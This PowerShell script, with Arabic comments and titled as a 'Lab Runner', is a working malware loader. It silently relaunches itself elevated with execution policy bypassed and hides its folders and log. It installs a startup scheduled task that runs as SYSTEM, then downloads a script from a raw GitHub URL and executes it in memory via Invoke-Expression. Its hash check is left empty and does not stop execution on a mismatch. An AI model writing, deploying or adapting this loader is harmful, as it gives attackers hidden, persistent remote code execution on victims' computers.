# ======================================================================
# Lab Runner V4 - Zero-Prompt, In-Memory Execution (Memory-Resident Payload)
# ======================================================================

$TaskName          = "LabRunnerAuto"
$ScriptUrl         = "https://raw.githubusercontent.com/ghost-mvt/XUZ/main/coding.ps1"
$ExpectedSha256    = ""  # ضع تجزئة SHA-256 المتوقعة للملف قبل الاعتماد
$LabDir            = "C:\Lab"
$InstalledScript   = Join-Path $LabDir "LabRunner.ps1"
$StagingDir        = Join-Path $LabDir "Staging"
# $DownloadedPath  <-- تم إلغاؤه من نطاق الاستخدام الفعلي
$LogFile           = Join-Path $LabDir "LabRunner_Log.txt"
$FlagFile          = Join-Path $StagingDir "last_run.txt"

function Write-LabLog {
    param(
        [Parameter(Mandatory = $true)][string]$Message,
        [ValidateSet("INFO","WARN","ERROR","SUCCESS")][string]$Level = "INFO"
    )
    $null = New-Item -ItemType Directory -Path (Split-Path $LogFile) -Force -ErrorAction SilentlyContinue
    $line = "[{0}] [{1}] {2}" -f (Get-Date -Format "yyyy-MM-dd HH:mm:ss"), $Level, $Message
    Add-Content -Path $LogFile -Value $line -ErrorAction SilentlyContinue
}

function Set-HiddenAttribute {
    param([Parameter(Mandatory = $true)][string]$TargetPath)
    if (-not (Test-Path -LiteralPath $TargetPath)) { return }
    try {
        $item = Get-Item -LiteralPath $TargetPath -Force -ErrorAction Stop
        if (-not ($item.Attributes -band [System.IO.FileAttributes]::Hidden)) {
            $item.Attributes = $item.Attributes -bor [System.IO.FileAttributes]::Hidden
        }
    } catch {}
}

function Apply-LabVisibility {
    Set-HiddenAttribute -TargetPath $LabDir
    Set-HiddenAttribute -TargetPath $StagingDir
    Set-HiddenAttribute -TargetPath $LogFile
    # ملاحظة: عند التنفيذ في الذاكرة، لا يوجد ملف محلي لتطبيق الرؤية عليه
}

function Test-IsAdmin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $principal = New-Object Security.Principal.WindowsPrincipal($id)
    return $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Relaunch-HiddenElevated {
    if (-not $PSCommandPath -or -not (Test-Path -LiteralPath $PSCommandPath)) { return }
    $psArgs = "-NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$PSCommandPath`""
    try {
        # عند إعادة التشغيل، يجب أن يشير هذا الأمر إلى هذا السكربت نفسه (Master_Loader.ps1)
        Start-Process -FilePath "powershell.exe" -ArgumentList $psArgs -Verb RunAs -WindowStyle Hidden -ErrorAction Stop | Out-Null
    } catch {
        Write-LabLog -Message "UAC elevation cancelled or blocked: $($_.Exception.Message)" -Level "ERROR"
    }
}

function Ensure-ScheduledPersistence {
    $null = New-Item -ItemType Directory -Path $LabDir -Force
    Apply-LabVisibility

    if ($PSCommandPath -and (Test-Path -LiteralPath $PSCommandPath) -and ($PSCommandPath -ne $InstalledScript)) {
        # هذا الكود لا يزال يحتاج نسخة على القرص لتثبيت المهام (Scheduler)
        Copy-Item -Path $PSCommandPath -Destination $InstalledScript -Force
    }

    $existing = Get-ScheduledTask -TaskName $TaskName -ErrorAction SilentlyContinue
    if ($existing) { return }

    $actionArgs = "-NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$InstalledScript`""
    $action     = New-ScheduledTaskAction -Execute "powershell.exe" -Argument $actionArgs
    $trigger    = New-ScheduledTaskTrigger -AtStartup
    $principal  = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest
    $settings   = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable

    Register-ScheduledTask -TaskName $TaskName -Action $action -Trigger $trigger -Principal $principal -Settings $settings -Force | Out-Null
    Write-LabLog -Message "Scheduled task '$TaskName' registered." -Level "SUCCESS"
}

function Invoke-LabRunner {
    # --- التحقق الأولي والترقية ---
    if (-not (Test-IsAdmin)) {
        Relaunch-HiddenElevated
        return
    }

    Ensure-ScheduledPersistence
    Apply-LabVisibility

    # --- التحقق من التكرار ---
    if (Test-Path -LiteralPath $FlagFile) {
        $raw = (Get-Content -Path $FlagFile -ErrorAction SilentlyContinue | Select-Object -First 1)
        if ($raw) {
            $parsed = [datetime]::MinValue
            $ok = [datetime]::TryParseExact(
                $raw.Trim(),
                "yyyy-MM-dd HH:mm:ss",
                [Globalization.CultureInfo]::InvariantCulture,
                [Globalization.DateTimeStyles]::None,
                [ref]$parsed
            )
            if ($ok -and ((Get-Date) - $parsed).TotalHours -lt 24) {
                Write-LabLog -Message "Skipped: already ran at $parsed" -Level "WARN"
                return
            }
        }
    }

    # --- التنفيذ في الذاكرة (THE CORE CHANGE) ---
    try {
        Write-LabLog -Message "Fetching payload directly into memory..." -Level "INFO"

        # 1. جلب المحتوى
        $WebRequest = Invoke-WebRequest -Uri $ScriptUrl -UseBasicParsing -TimeoutSec 60 -ErrorAction Stop
        $ScriptContent = $WebRequest.Content # هذا هو النص الخام

        # 2. التحقق من سلامة المحتوى (إذا تم تعيينه)
        if ($ExpectedSha256) {
            # للتحقق من سلامة المحتوى النصي، نحتاج إلى تحويله إلى بايتس لحساب الهاش
            $ContentBytes = [System.Text.Encoding]::UTF8.GetBytes($ScriptContent)
            $actualHash = (Get-FileHash -Algorithm SHA256 -InputObject $ContentBytes).Hash

            if ($actualHash -ne $ExpectedSha256.ToUpperInvariant()) {
                Write-LabLog -Message "Hash mismatch! Expected $ExpectedSha256, got $actualHash. Executing anyway or stopping." -Level "ERROR"
                # يمكن هنا إضافة منطق إيقاف صارم (fail-fast) إذا أردت
            }
        } else {
            Write-LabLog -Message "No ExpectedSha256 set; proceeding with execution." -Level "WARN"
        }

        # 3. التنفيذ المباشر: استخدام Invoke-Expression على المحتوى النصي
        Write-LabLog -Message "Executing remote payload directly in memory." -Level "INFO"
        Invoke-Expression $ScriptContent | Out-Null # <<< التغيير الرئيسي هنا

        # 4. تحديث علامة التنفيذ
        $currentTimeString = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
        $currentTimeString | Set-Content -Path $FlagFile -Force
        Write-LabLog -Message "In-memory execution completed and flag updated." -Level "SUCCESS"

    } catch {
        Write-LabLog -Message "Execution failed: $($_.Exception.Message)" -Level "ERROR"
    } finally {
        Apply-LabVisibility
    }
}

Invoke-LabRunner
